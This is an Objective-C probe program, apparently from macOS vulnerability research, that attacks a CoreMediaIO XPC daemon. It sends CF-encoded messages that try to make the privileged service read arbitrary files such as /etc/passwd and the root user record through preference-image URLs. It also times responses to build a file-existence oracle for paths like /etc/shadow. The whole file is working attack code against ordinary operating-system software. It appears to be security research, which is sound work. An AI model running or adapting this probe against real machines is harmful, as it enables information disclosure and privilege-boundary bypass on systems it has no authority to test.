/*
 * cmio_cfxpc_probe.m — Probe using CF-to-XPC message format
 *
 * The registerassistantservice extension endpoint uses xpc_messageGetCFString()
 * which calls _CFXPCCreateCFObjectFromXPCObject(). Our raw xpc_dictionary_set_string
 * for "MessageType" returns (null) in CFString extraction because the daemon
 * expects CF-encoded XPC objects (XPC representation of CFString, not raw XPC string).
 *
 * This probe uses _CFXPCCreateXPCObjectFromCFObject to properly encode CF objects
 * into the XPC message format the daemon expects.
 *
 * Build: clang -o cmio_cfxpc_probe cmio_cfxpc_probe.m \
 *        -framework Foundation -framework CoreFoundation -framework CoreMediaIO \
 *        -lobjc -fno-objc-arc -arch arm64
 */

#import <Foundation/Foundation.h>
#include <CoreFoundation/CoreFoundation.h>
#include <xpc/xpc.h>
#include <dlfcn.h>
#include <stdio.h>
#include <mach/mach_time.h>

static FILE *g_log = NULL;

static void logMsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

/* Import CF-XPC bridge functions */
typedef xpc_object_t (*CFToXPCFunc)(CFTypeRef);
typedef CFTypeRef (*XPCToCFFunc)(xpc_object_t);

static CFToXPCFunc _cfToXPC = NULL;
static XPCToCFFunc _xpcToCF = NULL;

static void initBridge(void) {
    _cfToXPC = (CFToXPCFunc)dlsym(RTLD_DEFAULT, "_CFXPCCreateXPCObjectFromCFObject");
    _xpcToCF = (XPCToCFFunc)dlsym(RTLD_DEFAULT, "_CFXPCCreateCFObjectFromXPCObject");
    logMsg("  CF-XPC bridge: cfToXPC=%p xpcToCF=%p\n", _cfToXPC, _xpcToCF);
}

/* Set a CF-encoded string value in an XPC dictionary */
static void xpcSetCFString(xpc_object_t dict, const char *key, const char *value) {
    if (_cfToXPC) {
        CFStringRef cfStr = CFStringCreateWithCString(NULL, value, kCFStringEncodingUTF8);
        xpc_object_t xpcStr = _cfToXPC(cfStr);
        if (xpcStr) {
            xpc_dictionary_set_value(dict, key, xpcStr);
        }
        CFRelease(cfStr);
    } else {
        /* Fallback to raw XPC string */
        xpc_dictionary_set_string(dict, key, value);
    }
}

/* Set a CF-encoded integer value */
static void xpcSetCFNumber(xpc_object_t dict, const char *key, int64_t value) {
    if (_cfToXPC) {
        CFNumberRef cfNum = CFNumberCreate(NULL, kCFNumberSInt64Type, &value);
        xpc_object_t xpcNum = _cfToXPC(cfNum);
        if (xpcNum) xpc_dictionary_set_value(dict, key, xpcNum);
        CFRelease(cfNum);
    } else {
        xpc_dictionary_set_int64(dict, key, value);
    }
}

/* Set CF-encoded data */
static void xpcSetCFData(xpc_object_t dict, const char *key, const void *data, size_t len) {
    if (_cfToXPC) {
        CFDataRef cfData = CFDataCreate(NULL, data, len);
        xpc_object_t xpcData = _cfToXPC(cfData);
        if (xpcData) xpc_dictionary_set_value(dict, key, xpcData);
        CFRelease(cfData);
    } else {
        xpc_dictionary_set_data(dict, key, data, len);
    }
}

/* Set CF-encoded boolean */
static void xpcSetCFBool(xpc_object_t dict, const char *key, BOOL value) {
    if (_cfToXPC) {
        xpc_object_t xpcBool = _cfToXPC(value ? kCFBooleanTrue : kCFBooleanFalse);
        if (xpcBool) xpc_dictionary_set_value(dict, key, xpcBool);
    } else {
        xpc_dictionary_set_bool(dict, key, value);
    }
}

static xpc_object_t sendAndWait(xpc_connection_t conn, xpc_object_t msg, double timeout) {
    __block xpc_object_t result = NULL;
    __block BOOL done = NO;

    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) != XPC_TYPE_ERROR) {
                result = reply;
                xpc_retain(result);
            }
            done = YES;
        });

    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:timeout];
    while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.05]];
    }
    return result;
}

static void dumpReply(xpc_object_t reply, const char *prefix) {
    if (!reply) { logMsg("%s(null reply)\n", prefix); return; }
    if (xpc_get_type(reply) != XPC_TYPE_DICTIONARY) {
        logMsg("%stype=%s: %s\n", prefix, xpc_type_get_name(xpc_get_type(reply)),
               xpc_copy_description(reply));
        return;
    }

    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
        xpc_type_t t = xpc_get_type(value);
        if (t == XPC_TYPE_STRING) {
            logMsg("%s[%s] = \"%s\"\n", prefix, key, xpc_dictionary_get_string(reply, key));
        } else if (t == XPC_TYPE_INT64) {
            logMsg("%s[%s] = %lld (int64)\n", prefix, key, xpc_dictionary_get_int64(reply, key));
        } else if (t == XPC_TYPE_BOOL) {
            logMsg("%s[%s] = %s (bool)\n", prefix, key,
                   xpc_dictionary_get_bool(reply, key) ? "true" : "false");
        } else if (t == XPC_TYPE_DATA) {
            size_t len = xpc_data_get_length(value);
            logMsg("%s[%s] = <data len=%zu>", prefix, key, len);
            if (len > 0 && len <= 64) {
                const uint8_t *bytes = xpc_data_get_bytes_ptr(value);
                logMsg(" hex=");
                for (size_t j = 0; j < len && j < 32; j++) logMsg("%02x", bytes[j]);
                if (len > 32) logMsg("...");
            }
            logMsg("\n");
        } else if (t == XPC_TYPE_ARRAY) {
            size_t cnt = xpc_array_get_count(value);
            logMsg("%s[%s] = <array count=%zu>\n", prefix, key, cnt);
            xpc_array_apply(value, ^bool(size_t idx, xpc_object_t aval) {
                if (idx < 5) logMsg("%s  [%zu] %s\n", prefix, idx, xpc_copy_description(aval));
                else if (idx == 5) logMsg("%s  ...\n", prefix);
                return true;
            });
        } else if (t == XPC_TYPE_DICTIONARY) {
            logMsg("%s[%s] = <dict>\n", prefix, key);
        } else {
            /* Try CF decode */
            if (_xpcToCF) {
                CFTypeRef cf = _xpcToCF(value);
                if (cf) {
                    CFStringRef desc = CFCopyDescription(cf);
                    if (desc) {
                        char buf[512];
                        CFStringGetCString(desc, buf, sizeof(buf), kCFStringEncodingUTF8);
                        logMsg("%s[%s] = CF:%s\n", prefix, key, buf);
                        CFRelease(desc);
                    }
                    CFRelease(cf);
                    return true;
                }
            }
            logMsg("%s[%s] = <%s>\n", prefix, key, xpc_type_get_name(t));
        }
        return true;
    });
}

/* Decode any reply values back to CF */
static void dumpReplyCF(xpc_object_t reply, const char *prefix) {
    if (!reply || xpc_get_type(reply) != XPC_TYPE_DICTIONARY) return;
    if (!_xpcToCF) return;

    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
        CFTypeRef cf = _xpcToCF(value);
        if (cf) {
            CFStringRef desc = CFCopyDescription(cf);
            if (desc) {
                char buf[1024];
                CFStringGetCString(desc, buf, sizeof(buf), kCFStringEncodingUTF8);
                logMsg("%sCF[%s] = %s\n", prefix, key, buf);
                CFRelease(desc);
            }
            CFRelease(cf);
        }
        return true;
    });
}

/* ================================================================ */

static void testExtensionWithCFFormat(void) {
    logMsg("\n=== Extension Endpoint with CF-encoded messages ===\n\n");

    const char *service = "com.apple.cmio.registerassistantservice.system-extensions";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.3]];

    /* Test: get-preference-domain with CF-encoded MessageType */
    logMsg("--- get-preference-domain (CF format) ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "get-preference-domain");
        logMsg("  Message: %s\n", xpc_copy_description(msg));

        xpc_object_t reply = sendAndWait(conn, msg, 3.0);
        logMsg("  Reply:\n");
        dumpReply(reply, "    ");
        dumpReplyCF(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Test: get-preference-value */
    logMsg("\n--- get-preference-value (CF format) ---\n");
    {
        static const char *keys[] = {
            "AllowScreenCaptureDevices",
            "CameraHistoryEnabled",
            "CameraOverrideHistoryEnabled",
            NULL
        };
        for (int i = 0; keys[i]; i++) {
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpcSetCFString(msg, "MessageType", "get-preference-value");
            xpcSetCFString(msg, "preference-key", keys[i]);

            xpc_object_t reply = sendAndWait(conn, msg, 2.0);
            logMsg("  %s:\n", keys[i]);
            dumpReply(reply, "    ");
            dumpReplyCF(reply, "    ");
            if (reply) xpc_release(reply);
        }
    }

    /* Test: set-preference-value then read back */
    logMsg("\n--- set + get preference (CF format) ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_cftest");
        xpcSetCFString(msg, "preference-value", "hello_from_research");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  set _cmio_cftest:\n");
        dumpReply(reply, "    ");
        dumpReplyCF(reply, "    ");
        if (reply) xpc_release(reply);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "get-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_cftest");

        reply = sendAndWait(conn, msg, 2.0);
        logMsg("  get _cmio_cftest:\n");
        dumpReply(reply, "    ");
        dumpReplyCF(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Test: get-preference-image - THE FILE READ TARGET */
    logMsg("\n--- get-preference-image (CF format) ---\n");

    /* First try: Set a pref to a URL string, then request image */
    logMsg("  Step 1: set preference to file URL\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_img_test");
        xpcSetCFString(msg, "preference-value", "file:///etc/passwd");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  set result:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);
    }

    logMsg("  Step 2: request image for that preference\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "get-preference-image");
        xpcSetCFString(msg, "preference-key", "_cmio_img_test");
        xpcSetCFNumber(msg, "preference-image-fill-width", 100);
        xpcSetCFNumber(msg, "preference-image-fill-height", 100);

        xpc_object_t reply = sendAndWait(conn, msg, 3.0);
        logMsg("  image result:\n");
        dumpReply(reply, "    ");
        dumpReplyCF(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Second try: Use preference-image-url directly */
    logMsg("\n  Step 3: preference-image-url in message\n");
    {
        static const char *urls[] = {
            "file:///etc/passwd",
            "file:///etc/hosts",
            "file:///System/Library/CoreServices/SystemVersion.plist",
            "file:///System/Library/CoreServices/CoreTypes.bundle/Contents/Resources/AlertCautionIcon.icns",
            NULL
        };
        for (int i = 0; urls[i]; i++) {
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpcSetCFString(msg, "MessageType", "get-preference-image");
            xpcSetCFString(msg, "preference-key", "_cmio_img_test");
            xpcSetCFString(msg, "preference-image-url", urls[i]);
            xpcSetCFNumber(msg, "preference-image-fill-width", 100);
            xpcSetCFNumber(msg, "preference-image-fill-height", 100);

            xpc_object_t reply = sendAndWait(conn, msg, 3.0);
            logMsg("  %s:\n", urls[i]);
            dumpReply(reply, "    ");
            dumpReplyCF(reply, "    ");
            if (reply) xpc_release(reply);
        }
    }

    /* Third try: Write PNG data as preference, request as image */
    logMsg("\n  Step 4: PNG data as preference value\n");
    {
        /* 1x1 red PNG */
        static const unsigned char minPNG[] = {
            0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a,
            0x00, 0x00, 0x00, 0x0d, 0x49, 0x48, 0x44, 0x52,
            0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01,
            0x08, 0x02, 0x00, 0x00, 0x00, 0x90, 0x77, 0x53,
            0xde, 0x00, 0x00, 0x00, 0x0c, 0x49, 0x44, 0x41,
            0x54, 0x08, 0xd7, 0x63, 0xf8, 0xcf, 0xc0, 0x00,
            0x00, 0x00, 0x02, 0x00, 0x01, 0xe2, 0x21, 0xbc,
            0x33, 0x00, 0x00, 0x00, 0x00, 0x49, 0x45, 0x4e,
            0x44, 0xae, 0x42, 0x60, 0x82
        };

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_png_test");
        xpcSetCFData(msg, "preference-value", minPNG, sizeof(minPNG));

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        logMsg("  set PNG data:\n");
        dumpReply(reply, "    ");
        if (reply) xpc_release(reply);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "get-preference-image");
        xpcSetCFString(msg, "preference-key", "_cmio_png_test");
        xpcSetCFNumber(msg, "preference-image-fill-width", 100);
        xpcSetCFNumber(msg, "preference-image-fill-height", 100);

        reply = sendAndWait(conn, msg, 3.0);
        logMsg("  get PNG image:\n");
        dumpReply(reply, "    ");
        dumpReplyCF(reply, "    ");
        if (reply) xpc_release(reply);
    }

    /* Test: list - get registered extensions */
    logMsg("\n--- list (CF format) ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "list");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        dumpReplyCF(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test: endpoints */
    logMsg("\n--- endpoints (CF format) ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "endpoints");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        dumpReplyCF(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* Test: all-endpoint-uids */
    logMsg("\n--- all-endpoint-uids (CF format) ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "all-endpoint-uids");

        xpc_object_t reply = sendAndWait(conn, msg, 2.0);
        dumpReply(reply, "  ");
        dumpReplyCF(reply, "  ");
        if (reply) xpc_release(reply);
    }

    /* FILE EXISTENCE TIMING ORACLE with CF format */
    logMsg("\n--- Timing Oracle (CF format) ---\n");
    {
        struct { const char *path; const char *expect; } paths[] = {
            { "file:///etc/passwd", "EXISTS" },
            { "file:///etc/hosts", "EXISTS" },
            { "file:///etc/shadow", "NOEXIST" },
            { "file:///tmp/NONEXISTENT_7382917.png", "NOEXIST" },
            { "file:///System/Library/CoreServices/SystemVersion.plist", "EXISTS" },
            { "file:///private/var/db/dslocal/nodes/Default/users/root.plist", "EXISTS" },
            { "file:///private/var/db/dslocal/nodes/Default/users/FAKE_USER_99.plist", "NOEXIST" },
            { NULL, NULL }
        };

        for (int i = 0; paths[i].path; i++) {
            double totalMs = 0;
            for (int r = 0; r < 5; r++) {
                xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
                xpcSetCFString(msg, "MessageType", "get-preference-image");
                xpcSetCFString(msg, "preference-key", "_timing");
                xpcSetCFString(msg, "preference-image-url", paths[i].path);
                xpcSetCFNumber(msg, "preference-image-fill-width", 1);
                xpcSetCFNumber(msg, "preference-image-fill-height", 1);

                uint64_t t0 = mach_absolute_time();
                xpc_object_t reply = sendAndWait(conn, msg, 2.0);
                uint64_t t1 = mach_absolute_time();

                mach_timebase_info_data_t tb;
                mach_timebase_info(&tb);
                double ms = (double)(t1 - t0) * tb.numer / tb.denom / 1e6;
                totalMs += ms;
                if (reply) xpc_release(reply);
            }
            logMsg("  %s [%s] avg=%.2fms\n", paths[i].path, paths[i].expect, totalMs / 5.0);
        }
    }

    /* Cleanup */
    logMsg("\n--- Cleanup ---\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_cftest");
        xpcSetCFString(msg, "preference-value", "");
        sendAndWait(conn, msg, 1.0);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_img_test");
        xpcSetCFString(msg, "preference-value", "");
        sendAndWait(conn, msg, 1.0);

        msg = xpc_dictionary_create(NULL, NULL, 0);
        xpcSetCFString(msg, "MessageType", "set-preference-value");
        xpcSetCFString(msg, "preference-key", "_cmio_png_test");
        xpcSetCFString(msg, "preference-value", "");
        sendAndWait(conn, msg, 1.0);
    }

    xpc_connection_cancel(conn);
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        g_log = fopen("/Users/dmaynor/code/apple-vuln-research/artifacts/cmio-probe/cfxpc_probe.log", "w");

        logMsg("==============================================\n");
        logMsg("CMIO CF-XPC Format Probe\n");
        logMsg("PID: %d  UID: %d\n", getpid(), getuid());
        logMsg("Date: %s\n", [[[NSDate date] description] UTF8String]);
        logMsg("==============================================\n");

        initBridge();
        testExtensionWithCFFormat();

        logMsg("\n==============================================\n");
        logMsg("Probe complete.\n");
        logMsg("==============================================\n");

        if (g_log) fclose(g_log);
    }
    return 0;
}
